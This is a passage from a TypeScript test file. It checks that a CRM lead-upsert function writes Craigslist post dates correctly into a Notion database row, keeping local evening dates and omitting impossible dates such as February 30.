  await crm.upsertLeads(user, [lead({ name: 'Evening post', url: 'https://reno.craigslist.org/x/evening.html', posted: '2026-11-25T20:30:00-0800' })]);
  const ins = calls.find((x) => x.slug === 'NOTION_INSERT_ROW_DATABASE')!;
  assert.equal(valueOf(ins.args.properties, 'Posted'), '2026-11-25');
});

test('an impossible posted date is left out rather than rolled over to another day', async () => {
  calls.length = 0;
  await crm.upsertLeads(user, [lead({ name: 'Bad date', url: 'https://reno.craigslist.org/x/baddate2.html', posted: '2026-02-30' })]);
  const ins = calls.find((x) => x.slug === 'NOTION_INSERT_ROW_DATABASE')!;
  assert.equal(valueOf(ins.args.properties, 'Posted'), undefined);
});
